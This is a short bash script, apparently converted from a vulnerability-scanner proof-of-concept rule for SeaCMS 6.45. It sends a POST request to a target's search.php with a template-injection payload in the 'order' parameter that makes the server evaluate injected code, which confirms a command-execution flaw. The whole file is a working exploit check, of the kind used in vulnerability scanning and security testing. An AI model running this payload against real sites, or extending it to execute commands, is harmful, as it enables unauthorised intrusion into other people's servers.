#!/bin/bash
# Converted from pocs\seacmsv645-command-exec.yml

rand1=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))
rand2=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/search.php?searchtype=5" "searchtype=5&order=}{end if} {if:1)print($rand1%2b$rand2);if(1}{end if}"
